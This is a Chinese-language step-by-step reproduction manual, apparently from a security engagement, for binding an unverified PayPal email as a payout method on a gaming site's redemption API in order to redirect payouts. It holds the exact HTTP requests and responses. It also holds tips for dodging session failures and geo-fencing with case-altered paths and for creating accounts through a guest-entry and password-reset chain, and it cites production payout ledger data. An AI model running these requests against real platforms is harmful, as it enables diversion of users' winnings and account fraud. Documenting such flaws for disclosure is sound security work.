# PayPal 收款方式零验证绑定 → 出款资金改道（复现手册）

## 原理
`POST /api/v1/redemptions/methods` 创建 PayPal 收款方式时只接收一个邮箱，服务端仅做格式校验：
不验证邮箱归属、不验证 PayPal 账户存在、不要求与站点注册邮箱 / KYC 实名一致，创建即写
`verifiedAt` 视为已验证。生产前端 bundle（3626/631 chunk）硬证据：paypal 分支 body 仅
`{type:"paypal", display:"PayPal · "+email.toLowerCase(), details:{paypalEmail}, replaceMethodId?}`，
无 holder name/phone/zip 字段；`profile{firstName,lastName,email,street,city,zip,province}`
仅在 `ez=true`（debit_card/ach）时附加，paypal 不发送；整个 bundle 无任何 PayPal
OAuth/verify/绑定确认流程。

## 前置条件
1. 任意已登录玩家会话（Cookie `connect.sid` 或 `Authorization: Bearer <accessToken>` 均可；
   实验环境可经匿名 `POST /api/v1/drawing/guest-entries` 造号 + forgot/reset + 大写
   `POST /api/v1/user/LOGIN` 取得——同库另有条目详述该造号链）。
2. 出款侧标志位前置（仅在要发起代付时需要）：`isKYC=true` + `isPhoneVerified=true` +
   余额 ≥ 50 SC。仅绑定收款方式只需要登录会话。

## 步骤

### 1）查看现有收款方式（只暴露邮箱 display，无姓名/地址字段）
```http
GET /api/v1/redemptions/methods HTTP/1.1
Host: <target>
Authorization: Bearer <玩家 token>
```
→ `HTTP 200` `data:[{_id,type:"paypal",display:"PayPal · <旧邮箱>",verifiedAt}]`

### 2）绑定任意第三方 PayPal 邮箱（与账号邮箱不同仍 201，建即 verified）
```http
POST /api/v1/redemptions/methods HTTP/1.1
Host: <target>
Cookie: connect.sid=<玩家会话>
Content-Type: application/json

{"type":"paypal","display":"PayPal · qa5146paypal@fldubai.com","details":{"paypalEmail":"qa5146paypal@fldubai.com"}}
```
→ `HTTP 201`
```json
{"_id":"6aeb812c119c7488d465b574","userId":"6aeb290c119c7488d4611c6d","type":"paypal","display":"PayPal · qa5146paypal@fldubai.com","details":{"paypalEmail":"qa5146paypal@fldubai.com"},"isActive":true,"verifiedAt":"2026-11-04T19:02:04.579Z","createdAt":"2026-11-04T19:02:04.580Z"}
```
无验证码、无确认邮件、无归属校验；`verifiedAt` 与 `createdAt` 同一毫秒级时间。

（测试邮箱为实验自建一次性邮箱，与站点账号邮箱 qa37981793796195@fldubai.com 完全不同。）

### 3）判据（确认生效）
再 `GET /api/v1/redemptions/methods`，回读应含新增方式 `isActive=true` 且带 `verifiedAt`；
旧方式不被替换（实测旧 paypal 方式 6aeb671b… 仍存在）、既有 pending 提现单不受影响。

## 生产侧佐证（判定"资金可改道"的依据）
以出款负责人（REDEMPTION_LEAD）只读会话 `GET /api/v1/redemptions/payouts?page=1&limit=100`
拉全量台账（11,232 笔）：
- 290 条现行 PayPal **collected**（已到账）代付的 `recipientName` 全为字面量 `"Recipient"`
  ——收款人姓名由平台固定发送占位值，不对收款人做任何校验；
- 最近 500 单 join 近期提现单得 107 条可关联记录，其中 **43 条 PayPal 收款邮箱 ≠ 站点账号
  邮箱且全部已 collected（真实到账）**；同一收款邮箱被两个不同玩家账号分别成功收款
  （示例玩家真实姓名/邮箱已脱敏，见原始 finding 187 台账证据）；
- 旁证（无账户验证设计）：`POST /withdrawal-requests` 请求体不含 recipientName/destination；
  `/withdrawal-requests/payout-status` 的 `payoutInfoNotes.paypal=null`（平台对 PayPal 无额外资料要求）。

## 影响
拿到一个已 KYC 玩家会话即可把出款收款地址改绑为攻击者自控 PayPal 邮箱，绕过"实名 KYC
与收款人一致"的预期控制，实现出款资金改道；且生产台账证明真实放款不校验收款人姓名。

## 失败时的常见原因
- 401/403：会话失效（Cookie 过期或 token 无效）——重新走造号/登录链取会话。
- 非 201：body 必须是 `display` + `details.paypalEmail` 双字段结构，`display` 需保持
  `"PayPal · <email小写>"` 前缀格式（与前端 bundle 一致），缺 `details` 或前缀可能被格式校验拒。
- 新方式未出现在 methods 列表：确认返回 `isActive=true` 后重查列表；旧方式仍在属正常
  （新增不替换，发起代付时选择新方式即可）。
- GEO 围栏拦截：本接口实测未受 GEO 拦截（登录环节若被拦，用路径大小写变体绕过，见同库条目）。

## 证据来源
生产前端 bundle chunk（paypal 分支代码，无 OAuth/verify 流程）；2026-11-05 实测 201 创建
记录与 methods 回读；出款台账全量 11,232 笔统计（290 条 collected + 107 条关联中 43 条
收款邮箱≠账号邮箱）。原始证据见任务 #31 finding_id=187 的落盘产物。
